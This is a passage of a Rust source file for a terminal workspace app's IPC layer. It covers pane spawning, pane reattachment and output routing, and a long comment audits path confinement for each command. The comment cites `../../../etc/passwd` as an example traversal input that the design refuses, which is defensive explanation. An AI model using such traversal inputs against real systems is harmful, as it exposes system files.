//! The IPC surface between the Rust core and the workspace UI.
//!
//! Three rules shape this module.
//!
//! **Nothing blocking runs on the async runtime.** Git and database calls are
//! blocking, and a `git status` on a cold repository is slow enough to drop
//! frames, so they are moved to a blocking pool. The terminal write path is the
//! exception: it is a lock and a `write`, and pushing it through a task queue
//! would add latency to every keystroke.
//!
//! **Terminal bytes never become JSON.** Output is delivered over an IPC channel
//! as raw binary, arriving in the UI as an `ArrayBuffer`. Encoding a build log as
//! a JSON string array would cost several times the bytes and a parse per frame.
//!
//! **Every path the webview hands Rust is either confined or deliberately not, and
//! the list below says which.** Every command that takes a path, a directory, or an
//! executable name from the UI is named here. Which of them check anything is not a
//! question a reader should have to answer by reading every function body, and it is
//! not a question a separate document can keep answering correctly once the code
//! moves — so the audit lives beside the commands, and
//! `the_path_audit_names_every_command_that_takes_one` fails when one is added
//! without a line in it.
//!
//! *Confined to the open project **and to the worktrees Tervin cut for Threads*** by
//! [`confined_to_project`], which canonicalises before it compares, so `..` and a
//! symlink pointing out of the tree are the same case rather than one caught and one
//! missed:
//!
//! - [`fs_list_dir`] — the file explorer. It expands one directory at a time from
//!   paths a previous listing gave it, so nothing it legitimately asks for is
//!   outside the project. A symlinked directory that leaves the project is refused
//!   with the destination named, which is a real behaviour change: the tree used to
//!   follow it.
//! - [`fs_read_text`] — the markdown viewer. Same helper as the explorer above and
//!   deliberately not a second rule: it is handed paths that listing produced, and
//!   two containments for one tree would be two answers to the same question. A
//!   symlink resolving outside the project is refused with the destination named,
//!   which is the case worth stating — `docs/notes.md` can point anywhere.
//! - [`fs_write_text`] — the same panel, saving. The same helper again and for a
//!   sharper version of the same reason: the explorer, the viewer and the writer
//!   answering to three boundaries would mean a file could be listed, read, and then
//!   written somewhere none of them was talking about. It is the only write route in
//!   this module that a path from the webview reaches, and it replaces a file that
//!   already exists — `confined_to_project` canonicalises, so a path naming nothing is
//!   refused before the question of creating it arises.
//! - [`fs_watch_open`] and [`fs_watch_close`] — the same panel again, saying which files
//!   it has on screen. The same helper for a fourth and fifth time and for the reason
//!   the three above give: a path that could be watched but not read, or read but not
//!   watched, would be a fourth answer to a question that has one. Neither writes
//!   anything; what `fs_watch_open` takes besides the path is the text the panel already
//!   holds, and what it grants is a `stat` and a read of a file the same caller could
//!   have read anyway.
//! - [`git_status`] — its optional `path` chooses which directory git is asked
//!   about, and git does not bound that the way it bounds a pathspec: pointed at
//!   another repository it reports that repository in full. Only the requested
//!   directory is confined. The repository git then finds by walking up from it may
//!   still enclose the project, because that is also true of the default, and a
//!   project opened at `repo/crates` has to keep reporting `repo`'s status.
//! - [`git_identity`]: the same argument confined the same way, for the same reason:
//!   `git config --get user.name` resolves against the repository it is run in, so a
//!   directory outside the project would answer with a different checkout's identity.
//! - [`git_diff`], [`git_apply_hunks`], [`review_attribution`] and [`review_deletions`] — each takes an
//!   optional `root`, which is the working tree the question is about rather than a
//!   file inside it. Review reads a Thread's own checkout through it, which is the
//!   only way the surface says anything true while isolated worktrees are the default.
//!   Git bounds a path to the repository, which can enclose the project. Review
//!   also checks each `path` against the confined directory before asking for a diff.
//!   `git_apply_hunks` rebuilds the patch from that diff for the selected hunks.
//!
//! - [`git_resolve_conflict`], [`git_operation_continue`], [`git_operation_abort`],
//!   [`git_stash_apply`], [`git_stash_pop`], [`git_rebase_plan`], [`git_rebase_run`],
//!   [`checkpoint_list`], [`checkpoint_restore`], [`git_blame_with_agent`] and
//!   [`proofmesh_reach`]: their `root` is
//!   exactly one of the checkouts `crate::review_git` lists. The `path` of the first is one git
//!   lists as unmerged there, and of the last one HEAD holds, so neither reaches a file
//!   outside it.
//!
//! The second root exists because a Thread's edits are outside the project on
//! purpose — [`place_thread`] checks each one out under
//! `tervin_core::paths::worktrees_dir()`, so a confinement that knew only the project
//! root would refuse every question about the work agents are actually doing. What is
//! accepted is what `AppState::worktrees` holds: a checkout this process created and
//! has not removed. The registry is the check, never the shape of the path.
//!
//! That registry is also the limit on what Review can be pointed at. A worktree kept
//! because it held uncommitted work outlives the process that made it, and after a
//! restart it is on disk, listed by [`thread_worktrees`], and in no registry — so it
//! is named there and not readable here. Accepting it on the strength of its branch
//! prefix would make the shape of a path the check, which is the thing this boundary
//! exists to not do.
//!
//! The remaining git commands — [`git_stage`], [`git_unstage`], [`git_branches`],
//! [`git_log`] — still resolve against `AppState::project_root` alone. That is a limit
//! and not a protection, and it is why Review's staging controls act on the tree its
//! diff came from and its branch and log panels do not.
//!
//! *Bounded by something other than a check here*, which is why adding one would be
//! duplication that later reads as the only protection:
//!
//! - [`git_stage`], [`git_unstage`] — every `path`
//!   is a git pathspec run with the repository root as the working directory, and
//!   git exits 128 with "is outside repository" for `../x` and for `/etc/x` alike.
//! - [`path_complete`] — `relative_to` is a string prefix filter over an in-memory
//!   snapshot whose entries are paths *relative to* the project root, produced by the
//!   index walk. The command touches the filesystem not at all, so the index root is
//!   the bound and a `..` matches nothing rather than escaping.
//! - [`workflow_plan`] — `path` is matched against the listing `.tervin/` discovery just
//!   produced, and nothing is ever joined onto it. A path naming a file that is not one
//!   of the workflows found is refused by name, so `../../../etc/passwd` is not a
//!   traversal to catch: it is simply not in the list. What the command then reads is a
//!   file discovery already read.
//! - [`notebook_open`] and [`notebook_plan`] — the same rule and the same reason: `path`
//!   is the handle discovery produced for one of the notebooks it found, matched against
//!   that listing and never joined. A path it does not hold is refused; a file that *is*
//!   in `.tervin/notebooks/` and could not be read comes back with the sentence saying
//!   why, rather than as "no such notebook" about a file the user can see.
//! - [`workflow_export`] and [`notebook_export`] — their `path` is the same handle under
//!   the same rule, matched against the listing and never joined. Their `destination` is
//!   the other half and is unconfined; it is argued for below.
//! - [`workspace_layout_read`] — `path` is matched against the layouts the request's own
//!   discovery listed, and never joined. Nothing is opened at all: the text returned is
//!   the text that discovery read, through a handle with no link followed below
//!   `.tervin/`, and hashed into the digest consent is checked against (spec 051).
//! - [`workspace_layout_dirs`] — each of `dirs` is refused without touching the disk when
//!   it is absolute, empty, holds a NUL or is past 4096 bytes; otherwise it is joined onto
//!   the project root, canonicalised, and answered as resolved only inside the canonical
//!   root, else named as outside with where it led. It reads no file. The shell a layout
//!   opens is started later, by path, so this is the last check before it starts and not
//!   containment through it.
//! - [`notebook_save`] — the one path here that cannot be matched against a listing,
//!   because a notebook saved for the first time is in none. So it is checked
//!   syntactically instead, by [`notebook_file`]: first component `notebooks`, at most
//!   four components, every component letters, digits, `.`, `-` or `_` and never
//!   starting with a dot, and a `.md` at the end. `..` is not a case to catch under that
//!   rule — it starts with a dot — and no component can hold a separator to escape with.
//!   It is deliberately not [`confined_to_project`], which canonicalises and therefore
//!   needs the file to already exist.
//! - [`thread_start`] and [`thread_send`] attachments — an `Attachment::File` becomes
//!   the line "Relevant file: <path>" in the prompt. Tervin does not open it. Naming
//!   a path to an agent that can already read the filesystem is not Tervin reading
//!   it, and this is the boundary that keeps "never send anything the user did not
//!   attach" true.
//!
//! - [`rules_project_answer`] — `root` is a project the window showed the policy file of. Only
//!   `<root>/.tervin/policy.yaml` is read, whole and with no link followed
//!   (`workspace_dir::policy`); an approval needs its digest, which only that read gives, and
//!   the main window and Touch ID. Rules it puts in force speak only inside `root`.
//!
//! *Reaches no filesystem*, so there is nothing to confine and a check would be
//! theatre:
//!
//! - [`rules_evaluate`] — `cwd` is classified as a string and recorded in the audit; `pane`
//!   only looks up the place the host already records for that pane.
//! - [`rules_preview`] — `cwd` is put to the rules as [`rules_evaluate`] puts it and recorded
//!   nowhere; the engine canonicalises it to place it among project roots and opens nothing.
//! - [`command_inspect`] — the same string, handed to the same classifier, which reads
//!   it to describe a side effect and never opens it.
//! - [`connection_launch_spec`] — `cwd` is copied into the returned spec, which is
//!   shown to the user and becomes real only if it comes back through `pty_spawn`.
//! - [`connection_profile_save`] — the `cwd` on a saved connection is stored as JSON
//!   in the settings table and, on the way back out, copied into a launch spec
//!   exactly as above. It is refused outright for the kinds that would ignore it,
//!   which is a check about honesty rather than about containment.
//! - [`pty_attach`] — `cwd` is what the pane's new `BlockBuilder` records as the
//!   directory its Blocks ran in, and whose last component becomes the project label.
//!   Nothing is opened and nothing is joined onto it. The shell being taken over chose
//!   its own directory before this process existed and keeps it either way; this is
//!   only what the window remembers of it, which is why it is a label and not a
//!   location. A wrong value mislabels Blocks in the rail and reaches no file. It is
//!   deliberately not confined for the same reason [`pty_spawn`]'s `cwd` is not — a
//!   pane the daemon is holding open somewhere outside the project is exactly the pane
//!   worth taking back.
//! - [`scrollback_save`] — `cwd` is stored as a column.
//! - [`save_scrollback`] — the body of [`scrollback_save`], and the same column. Named
//!   in its own right because it is `pub` and reachable without a webview: the refusal
//!   it carries is a security decision, and one only a `#[tauri::command]` could reach
//!   would be one no test could drive.
//! - [`forget_directory`] — deletes the row with that key.
//! - [`recent_directories`] — takes a query, not a path. It does stat the paths it
//!   returns, to mark the ones that are gone, but those came from the shell hook
//!   recording directories the user was actually in.
//!
//! *Deliberately unconfined*, because a check would remove the feature rather than
//! protect it:
//!
//! - [`pty_spawn`] — a terminal that can only open a shell inside one directory is
//!   not a terminal.
//! - [`thread_start`] — `cwd` is where the agent works, and the user chooses it. What
//!   the agent does once it is there is gated by Tervin Rules, which is the control
//!   that exists for this; a confined `cwd` would suggest a second one that does not.
//! - [`set_project_root`] — this *is* the user naming a project. It rejects a path
//!   that is not a directory and accepts any directory on the machine, which is
//!   correct: every other bound on this list is measured from its result.
//! - [`follow_project_root`] — the same result reached by walking rather than by
//!   naming: `cwd` is a pane's working directory, and the root follows it. Unconfined
//!   for the reason above and for [`pty_spawn`]'s — a pane opened outside the project
//!   is most panes — but not unbounded. It resolves through `state::project_root_for`,
//!   which answers with the enclosing repository rather than the directory itself, and
//!   refuses `/`, the home directory, a path that is not a directory, and anything
//!   under a worktree Tervin cut for a Thread. Its body, [`follow_project`], is named
//!   here in its own right for the reason [`save_scrollback`] is: it is `pub` and
//!   reachable without a webview, and the refusals are the whole of what it is.
//!   That last refusal is the one that matters here: `AppState::worktrees` is the
//!   only thing that widens the confinement above, so a root that could move into a
//!   worktree would be the confinement measuring itself from a directory Tervin cut
//!   for an agent.
//! - [`shell_complete`] — `cwd` is the directory the line was typed in, and it decides
//!   the answer as much as the line does: `git checkout ` outside a repository offers
//!   nothing at all. Confining it to the project would break completion in every pane
//!   opened elsewhere, which is most of them. What runs there is the user's own
//!   compsys inside a `zsh -f` that reads none of their rc files — the same code the
//!   same Tab press would run in that directory, and nothing sourced from the
//!   directory itself.
//! - [`agents_add_acp`] and [`agents_save_profiles`] — `binary` is an executable to
//!   run, typed into Settings. Same decision as `pty_spawn`'s `program`.
//! - [`terminal_profiles_save`] — a terminal profile is a shell to run and a directory
//!   to run it in, both typed into Settings, and the whole point of naming one is that
//!   it opens somewhere other than here. Same decision as `pty_spawn`, whose argument
//!   it inherits: a terminal that can only open a shell inside one directory is not a
//!   terminal. What is checked instead is honesty — arguments with no program to pass
//!   them to, a font size no setting could undo, a default naming a profile that is not
//!   there — see `TerminalProfileConfig::problem`.
//! - [`terminal_profile_launch_spec`] — `cwd` is where a saved profile would open,
//!   copied into the returned spec and becoming real only if it comes back through
//!   `pty_spawn`. The profile it names is looked up in the set already loaded, so this
//!   reads no file the user did not already put in `terminals.toml`.
//! - [`open_path`] — outside the project *and* the home directory is a question for
//!   the user rather than a refusal, because the path was printed by a command they
//!   ran. See [`decide_and_open`].
//! - [`reveal_path`] — the same path, the same question and the same
//!   [`decide_and_open`], over a strictly smaller action: Finder is asked to select the
//!   item in its directory, so nothing is executed and no handler is chosen from an
//!   extension. It is a separate entry rather than a clause on the one above because
//!   the audit is a list of commands and not of decisions, and a reader counting the
//!   ways a path reaches the host has to find both.
//! - [`theme_import`] — the file the user chose in the open dialog, which is anywhere
//!   they keep files; confining it to the project would leave a theme importable only
//!   from inside a checkout. What comes back is not the file: the text is returned only
//!   if it parses as a theme document, a Ghostty theme of colours alone or an iTerm2
//!   colour scheme, so a path that is not one yields an error naming it rather than its
//!   contents. That is the bound, and it is narrower than a check on
//!   the path would be — see [`read_theme_file`]. Its sibling [`theme_export`] takes no
//!   path at all: the directory is Tervin's own and the file name is the theme's id,
//!   which must be a file name before anything is written.
//! - [`workflow_export`] and [`notebook_export`] — `destination` is where the user chose
//!   to put a file in the save dialog, which is anywhere they keep files; an export that
//!   could only write inside the project is not an export. Unlike [`theme_import`] this
//!   one *writes*, so the bound is on the other side: the contents are never the
//!   caller's. Both commands write a document `.tervin/` already holds, so the most this
//!   route can do is put a file the user can already read somewhere else on their own
//!   disk. It creates no directories and refuses a relative path, a directory, and
//!   anything the filesystem refused — see [`write_export`].
//!
//! One path on this list comes from neither the webview nor the user, and it is the
//! reason the list is a list rather than a rule:
//!
//! - [`navigation_for`] — the directory in a `tervin://project/…` link, handed to this
//!   process by macOS on behalf of whatever produced the link. It is measured against
//!   the same two roots as [`open_path`] and gets the opposite answer: outside them is a
//!   *refusal*, because the confirmation [`decide_and_open`] offers assumes a person who
//!   knows where the path came from, and here nobody does. [`open_project`], which is
//!   what acts on it, is `pub` and reachable without a webview for the reason
//!   [`save_scrollback`] is: a decision only a `#[tauri::command]` could reach is one no
//!   test can drive.

use crate::recorder::audit_row;
use crate::state::{AppState, PaneState, ThreadRuntime, ThreadWorktree};
use agent_runtime::runtime::{Attachment, LaunchConfig};
use agent_runtime::{AgentProfile, ImportCandidate, ProfileConfig};
use block_engine::{
    AuditRecord, BlockBuilder, BlockEvent, BlockFilter, BlockStatus, BlockSummary, NestedKind,
    PaneIntegration, PromptFilter,
};
use git_service::{DiffMode, FileDiff, RepoStatus};
use rules_engine::{
    ActionContext, ActionKind, ApprovalOutcome, ApprovalRequest, Decision, RulesEngine,
};
use serde::{Deserialize, Serialize};
use shell_integration::{HelpParsing, IntegrationStatus, Shell, ShellAliases};
use std::path::{Component, Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use tauri::ipc::{Channel, InvokeResponseBody};
use tauri::{AppHandle, Emitter, Manager, State};
use terminal_core::{PtyConfig, PtyEvent, ShellSignal};
use tervin_core::{BlockId, PaneId, SessionId, ThreadId, Timestamp};

/// Errors crossing the IPC boundary, rendered as a plain message for the UI.
#[derive(Debug, Serialize)]
pub struct CommandError {
    pub message: String,
    /// A short, stable code the UI can branch on.
    pub code: String,
}

impl CommandError {
    pub(crate) fn new(code: &str, message: impl std::fmt::Display) -> Self {
        Self {
            code: code.to_string(),
            message: message.to_string(),
        }
    }
}

impl<E: std::fmt::Display> From<E> for CommandError {
    fn from(e: E) -> Self {
        Self::new("error", e)
    }
}

pub(crate) type Result<T> = std::result::Result<T, CommandError>;

/// Run blocking work off the async runtime.
///
/// `pub(crate)` since phase 3: `work.rs` is a second file of `#[tauri::command]`s and
/// every one of them is database work. A second copy of this helper there would be a
/// second answer to the question the module header above opens with.
pub(crate) async fn blocking<T, F>(f: F) -> Result<T>
where
    F: FnOnce() -> Result<T> + Send + 'static,
    T: Send + 'static,
{
    tokio::task::spawn_blocking(f)
        .await
        .map_err(|e| CommandError::new("panic", e))?
}

// ============================================================ terminal

/// Everything needed to open a pane.
#[derive(Debug, Deserialize)]
pub struct SpawnRequest {
    pub cwd: Option<String>,
    pub cols: u16,
    pub rows: u16,
    /// Run this instead of the user's shell — the Tier 3 agent path.
    pub program: Option<String>,
    #[serde(default)]
    pub args: Vec<String>,
    #[serde(default)]
    pub env: Vec<(String, String)>,
    /// Attribute this pane's Blocks to a Thread.
    pub thread_id: Option<String>,
}

#[derive(Debug, Serialize)]
pub struct SpawnResponse {
    pub pane_id: String,
    pub shell: Option<Shell>,
    /// Whether the hook will load in this pane, whether by injection or because
    /// the user sourced it themselves.
    pub integration_installed: bool,
    /// Why integration is unavailable, when it is. Surfaced rather than leaving
    /// an empty Blocks list unexplained.
    pub integration_note: Option<String>,
}

/// Open a terminal pane and start streaming its output.
#[tauri::command]
pub async fn pty_spawn(
    state: State<'_, Arc<AppState>>,
    app: AppHandle,
    webview: tauri::Webview,
    request: SpawnRequest,
    on_output: Channel<InvokeResponseBody>,
) -> Result<SpawnResponse> {
    let pane_id = PaneId::new();
    let cwd = request
        .cwd
        .clone()
        .unwrap_or_else(|| state.project_root().display().to_string());

    let mut config = match &request.program {
        Some(program) => PtyConfig::command(
            pane_id.clone(),
            program.clone(),
            request.args.clone(),
            Some(cwd.clone()),
        ),
        None => PtyConfig::login_shell(pane_id.clone(), Some(cwd.clone())),
    };
    config.cols = request.cols.max(1);
    config.rows = request.rows.max(1);
    config.env = request.env.clone();
    // After the request's own pairs, so a profile cannot point an agent at another binary (#560).
    config
        .env
        .extend(crate::ctl::discovery::pane_env(pane_id.as_str()));

    // Shell integration, injected rather than requested.
    //
    // Blocks need the shell to report prompt boundaries. Asking the user to edit
    // their rc file first would mean the product does not work when they open it,
    // so Tervin injects the hook itself — via ZDOTDIR for zsh, --init-file for
    // bash, vendor_conf.d for fish — without modifying anything they own.
    let shell = Shell::detect(&config.program);
    let shell_dir = tervin_core::paths::shell_dir();

    let mut integration_active = false;
    let mut integration_note: Option<String> = None;

    // A hook the user sourced themselves already works, whatever this pane was
    // opened to run; injecting on top would load it twice.
    let already_sourced =
        shell.is_some_and(|shell| shell_integration::status(shell, &shell_dir).installed);

    // What this pane was opened to run, before injection rewrites any of it. Read
    // below to decide whether the pane's prompt starts out somewhere Tervin's hook
    // cannot reach — `ssh` — which is a statement about the command line and has to
    // be made from the one that was asked for.
    let launch_argv: Vec<String> = std::iter::once(config.program.clone())
        .chain(config.args.iter().cloned())
        .collect();

    if already_sourced {
        integration_active = true;
    } else if let Some(shell) = shell.filter(|_| injectable_launch(&request.program, &launch_argv))
    {
        let injection = shell_integration::prepare_injection(
            shell,
            &config.program,
            &shell_dir,
            state.injection_mode(),
        );
        if let Some(reason) = &injection.unavailable {
            integration_note = Some(reason.clone());
        } else if injection.is_active() {
            integration_active = true;
            // `apply_args` owns the ordering and the removals: `--init-file` has
            // to precede the shell's own arguments, PowerShell's `-Command` has to
            // follow them because it consumes everything after itself, and bash's
            // `-l` has to come off entirely — a login bash reads no `--init-file`,
            // so leaving it is a pane with no hook and no complaint.
            config.args = injection.apply_args(&config.args);
            config.env.extend(injection.env);
        }
    } else if let Some(program) = &request.program {
        // A managed command, `ssh` or tmux or an agent CLI, is not
        // Tervin's to reconfigure, so nothing was injected and no hook is claimed.
        // What that costs is not knowable from here: `ssh` reaches a shell whose rc
        // files Tervin has never seen, and the far side either loads a hook or does
        // not. So this states what Tervin did, and leaves the outcome to
        // `pane://integration`, which reports what the byte stream actually shows.
        //
        // Said at all because the alternative was silence: this branch used to leave
        // the note `None`, and the pane filled the gap with "Tervin has no shell hook
        // for this shell" — wrong twice over an SSH pane, because there is a hook and
        // the shell in question is on another machine.
        integration_note = Some(managed_command_note(program));
    }

    // Per-pane Block assembly.
    let mut builder = BlockBuilder::new(
        pane_id.clone(),
        SessionId::new(),
        cwd.clone(),
        state.spill_dir.clone(),
    );
    builder.set_thread(request.thread_id.clone().map(ThreadId::from_external));
    // A pane opened *as* a handoff has no local shell to bracket anything, so the
    // only statement of where its prompt is comes from the command it was started
    // with. Without this an SSH pane could never reach `unreported`.
    //
    // Only where Tervin injected nothing. A pane that got the hook is reporting, and
    // a `zsh` profile launched by name would otherwise be read as a subshell handoff
    // for the moment before its first mark arrives.
    if !integration_active {
        builder.set_launch_command(&launch_argv);
    }
    builder.set_project(
        std::path::Path::new(&cwd)
            .file_name()
            .and_then(|s| s.to_str())
            .map(String::from),
    );
    // Later edits of the trigger set reach this pane through `AppState::save_triggers`,
    // which pushes the new set into every open one rather than leaving each with whatever
    // was compiled when it started.
    state.open_pane(
        pane_id.clone(),
        PaneState {
            builder,
            thread_id: request.thread_id.clone().map(ThreadId::from_external),
            title: None,
            exited: false,
            supervisor_lost: None,
            window: webview.label().to_string(),
        },
    );

    // Live from its first byte: everything this pane will ever say is said by a child
    // this process started, so there is no replay for the gate below to hold back.
    let sink = pane_sink(
        state.inner().clone(),
        app.clone(),
        on_output,
        Arc::new(AtomicBool::new(true)),
    );

    state
        .terminals
        .spawn(config, sink)
        .map_err(|e| CommandError::new("pty_spawn", e))?;

    Ok(SpawnResponse {
        pane_id: pane_id.to_string(),
        shell,
        integration_installed: integration_active,
        integration_note,
    })
}

/// Where a pane's events go: the renderer, the Block engine, and the window.
///
/// One closure for both ways a pane arrives, because the two must behave identically
/// once the bytes are flowing — a second copy would be free to disagree about, say,
/// whether a colour-scheme query is answered, and the disagreement would only show up
/// in a reattached pane.
///
/// `live` is the one difference, and it is what a reattach needs. A pane taken over
/// from a daemon is sent what the daemon buffered before it is sent anything current,
/// and those bytes have already been through a `BlockBuilder` — in the process that
/// has since died, whose Blocks are on disk. Feeding them through again would record
/// every command in the replay a second time, and answering a colour-scheme query out
/// of it would write a reply to a question asked before Tervin restarted. So until the
/// boundary arrives the bytes are drawn and nothing else. `pty_spawn` passes a flag
/// that starts true, which costs it one relaxed load per flush.
fn pane_sink(
    state: Arc<AppState>,
    app: AppHandle,
    on_output: Channel<InvokeResponseBody>,
    live: Arc<AtomicBool>,
) -> Arc<dyn Fn(PtyEvent) + Send + Sync> {
    Arc::new(move |event: PtyEvent| match event {
        PtyEvent::Chunk(chunk) => {
            // Bytes to the renderer first: nothing else may delay drawing. Replayed
            // output goes here too — it is what the pane looked like, and the user is
            // owed the screen they left behind.
            let _ = on_output.send(InvokeResponseBody::Raw(chunk.bytes.clone()));

            if !live.load(Ordering::Acquire) {
                return;
            }

            // Colour-scheme handling before the Block engine, because it is not a Block
            // concern: it is the terminal answering a question the program asked.
            answer_color_scheme(&state, &chunk);

            // A program stating its own progress, OSC 9;4. Read off the chunk here
            // rather than routed through the Block engine, because the alternate
            // screen pauses Block capture and a TUI installer at 42% is exactly who
            // sends these. Live-only by position — replayed bytes returned above — so
            // a number from a run that already ended is never re-announced. Only the
            // last state in the chunk travels: the earlier ones were superseded
            // within the same flush, and this is current state, not history. JSON is
            // fine here — this is a parsed signal, not terminal bytes.
            let last_progress = chunk.signals.iter().rev().find_map(|s| match &s.signal {
                ShellSignal::Progress { progress } => Some(progress),
                _ => None,
            });
            if let Some(progress) = last_progress {
                let _ = app.emit(
                    "pane://progress",
                    serde_json::json!({
                        "paneId": chunk.pane_id.as_str(),
                        "progress": progress,
                    }),
                );
            }

            // A program stating its own status, OSC 7501, read here for the reasons
            // progress is: before the Block engine because a full-screen agent is
            // who reports one, live only by position, JSON because it is a parsed
            // signal. At most the last report and a prompt that began after it.
            for change in
                terminal_core::program_status_changes(chunk.signals.iter().map(|s| &s.signal))
            {
                let _ = app.emit(
                    "pane://program-status",
                    serde_json::json!({
                        "paneId": chunk.pane_id.as_str(),
                        "change": change,
                    }),
                );
            }

            // `133;B` is deliberately *not* announced here. It says the shell has drawn
            // a prompt and is reading, and what the UI wants from it is a column — which
            // only means anything at the point in the byte stream where the marker sits.
            // An event travels on a different transport from the bytes, so it cannot be
            // ordered against them, and the pane component ended up waiting for xterm's
            // whole write queue to drain instead: a column past any type-ahead the same
            // chunk carried. `TerminalPane.tsx` reads the marker out of the stream with
            // an OSC handler, which is why the bytes above go to the renderer verbatim.

            let events = match state.panes.write().get_mut(&chunk.pane_id) {
                Some(pane) => pane.builder.consume(&chunk),
                None => Vec::new(),
            };
            handle_block_events(&state, &app, events);
        }
        PtyEvent::SecureInput { pane_id, active } => {
            // Recorded before it is announced, and announced only on a change. The
            // window's own gates read the store's answer, so a pane must never be able
            // to be drawn as holding one before this crate would refuse a write for it.
            //
            // Deliberately outside the `live` check above. A pane replaying a daemon's
            // buffer is not producing Blocks, but it is a live pty that can be at a
            // password prompt right now — that is exactly what a reattach into a
            // half-finished `sudo` looks like, and the gates have to be closed for it.
            if state.set_secure_input(&pane_id, active) {
                let _ = app.emit(
                    SECURE_INPUT_EVENT,
                    serde_json::json!({ "paneId": pane_id.as_str(), "active": active }),
                );
            }
        }
        PtyEvent::Exited { pane_id, exit_code } => {
            let events = match state.panes.write().get_mut(&pane_id) {
                Some(pane) => {
                    // The record stays — the scrollback is still being read — so the
                    // exit is written onto it. `list-panes` on the control socket is
                    // what reads this back.
                    pane.exited = true;
                    pane.builder.on_session_end(exit_code)
                }
                None => Vec::new(),
            };
            handle_block_events(&state, &app, events);
            // A pane that has ended is reading nothing. Cleared without an event of its
            // own, because an `active: false` racing this one would be a claim about a
            // pane that has gone — `store.ts`'s `markPaneExited` drops the window's copy
            // on the exit it is already handling, which is the same edge arriving once
            // instead of twice.
            state.set_secure_input(&pane_id, false);
            // The Threads stay on disk — the conversation happened. Only the live
            // session mapping goes, so a new agent in a reused pane id starts clean.
            for thread_id in state.pane_agents.forget_pane(&pane_id) {
                let update = state.agent_blocks.turn_ended(&thread_id);
                if !update.abandoned.is_empty() {
                    crate::agent_blocks::apply(&state.store, &state.blocks, &app, update);
                }
            }
            state.blocks.events.pane_exited(pane_id.as_str(), exit_code);
            let _ = app.emit(
                "pane://exited",
                serde_json::json!({ "paneId": pane_id.as_str(), "exitCode": exit_code }),
            );
        }
    })
}

/// What a reattaching pane is told about the output it was just sent.
///
/// Carried on the pane's own output channel rather than as an event or a return value,
/// and that is the whole reason this type exists. A Tauri channel numbers its messages
/// and the JavaScript side delivers them in that order, so a boundary sent this way
/// arrives after the last replayed byte and before the first live one — which is the
/// only position it means anything from. An event on a different transport, or a value
/// resolved from the `invoke` promise, could land in the middle of the replay and put
/// the line the user reads above output it is meant to be under.
#[derive(Debug, Serialize)]
pub struct ReplayBoundary {
    /// Always `replayed`. What tells the channel's reader this message is a statement
    /// about the stream rather than more of it.
    pub kind: &'static str,
    pub pane_id: String,
    /// Output bytes the daemon replayed, all of which were sent before this.
    pub bytes: u64,
    /// Why the replay is less than everything the pane has written, if it is.
    ///
    /// The daemon's own words, carried across whole. `None` is a claim — it held all
    /// of it — and this process observed none of the loss, so it has nothing of its
    /// own to add.
    pub missing: Option<String>,
}

/// What an attach found.
#[derive(Debug, Serialize)]
pub struct AttachResponse {
    pub pane_id: String,
    /// Whether the supervisor reports the child still running.
    ///
    /// `false` is an answer and not a failure: the daemon watched the pane finish and
    /// still remembers it, which is a different fact from a pane it never had. Either
    /// way there is nothing to take over, and the caller opens a shell instead.
    pub alive: bool,
}

/// Take over a pane a previous Tervin process opened, and stream it from where it is.
///
/// The pane keeps the id the supervisor knows it by — that id is what a saved session
/// carries, and asking for it is the whole of the request. What comes back on
/// `on_output` is what the daemon buffered, then a [`ReplayBoundary`], then the pane
/// speaking now.
///
/// No shell integration is claimed here, and none can be: whether the hook is loaded is
/// a fact about a shell that has been running since before this process started, and
/// nothing observable from an attach settles it. The pane's own `pane://integration`
/// reports it from bytes, the same way it corrects every other guess in this file.
#[tauri::command]
pub async fn pty_attach(
    state: State<'_, Arc<AppState>>,
    app: AppHandle,
    webview: tauri::Webview,
    pane_id: String,
    cwd: Option<String>,
    on_output: Channel<InvokeResponseBody>,
) -> Result<AttachResponse> {
    let id = PaneId::from_external(pane_id);
    let cwd = cwd.unwrap_or_else(|| state.project_root().display().to_string());

    // A fresh builder for a shell that is not fresh, which is exactly what has to be
    // said out loud to the user: it starts `Unsynced`, so nothing is recorded until the
    // shell draws its next prompt. Deliberately given no launch command — that would
    // state where this pane's prompt is, and a pane in the middle of a command is not
    // at one. And no Thread: a pane hosting an agent Tervin launched is never written
    // to a session snapshot, so no reattach can be about one.
    let mut builder = BlockBuilder::new(
        id.clone(),
        SessionId::new(),
        cwd.clone(),
        state.spill_dir.clone(),
    );
    builder.set_project(
        std::path::Path::new(&cwd)
            .file_name()
            .and_then(|s| s.to_str())
            .map(String::from),
    );
    state.open_pane(
        id.clone(),
        PaneState {
            builder,
            thread_id: None,
            // No title and no exit: the shell has been running since before this
            // process started, so neither has been observed by it yet. The next
            // OSC 0/2 fills the title in.
            title: None,
            exited: false,
            // A pane taken back is a pane this window can see again, so whatever was
            // recorded about losing it is over. Written by replacing the record rather
            // than by clearing a field, because everything else about the pane — the
            // builder, its spill directory — is new here too.
            supervisor_lost: None,
            window: webview.label().to_string(),
        },
    );

    let live = Arc::new(AtomicBool::new(false));
    let sink = pane_sink(
        state.inner().clone(),
        app.clone(),
        on_output.clone(),
        Arc::clone(&live),
    );

    let boundary_live = Arc::clone(&live);
    let boundary = Box::new(move |replay: terminal_core::Replay| {
        let announced = serde_json::to_string(&ReplayBoundary {
            kind: "replayed",
            pane_id: replay.pane_id.to_string(),
            bytes: replay.bytes,
            missing: replay.missing,
        });
        // Announced before the gate opens, so the two cannot be reordered even in
        // principle: the line the user reads sits under the replay and above whatever
        // the pane says next.
        //
        // A boundary that could not be serialised — which nothing here can produce,
        // since every field is a string or a number — leaves the gate shut rather than
        // opening it silently. A pane that is drawing and not recording is a pane the
        // rail can still be honest about; one recording from an unknown point is not.
        match announced {
            Ok(json) => {
                let _ = on_output.send(InvokeResponseBody::Json(json));
                boundary_live.store(true, Ordering::Release);
            }
            Err(e) => tracing::error!("could not announce a replay boundary: {e}"),
        }
    });

    let status = match state.terminals.attach(&id, sink, boundary) {
        Ok(status) => status,
        Err(e) => {
            // Nothing will ever be delivered to it. Left behind, the builder would sit
            // in the map for the life of the window holding a spill directory for a
            // pane that never opened.
            state.panes.write().remove(&id);
            return Err(CommandError::new("pty_attach", e));
        }
    };

    if !status.alive {
        state.panes.write().remove(&id);
    }

    Ok(AttachResponse {
        pane_id: id.to_string(),
        alive: status.alive,
    })
}

/// The event a pane whose supervisor went away is woken by.
///
/// Its own name rather than `pane://exited`, and that is the whole point of it. An exit
/// is a child that finished and a status this process watched it finish with; this is a
/// window that can no longer see a child which may well still be running. A pane told
/// the first when the second happened would say "process exited" over a build that is
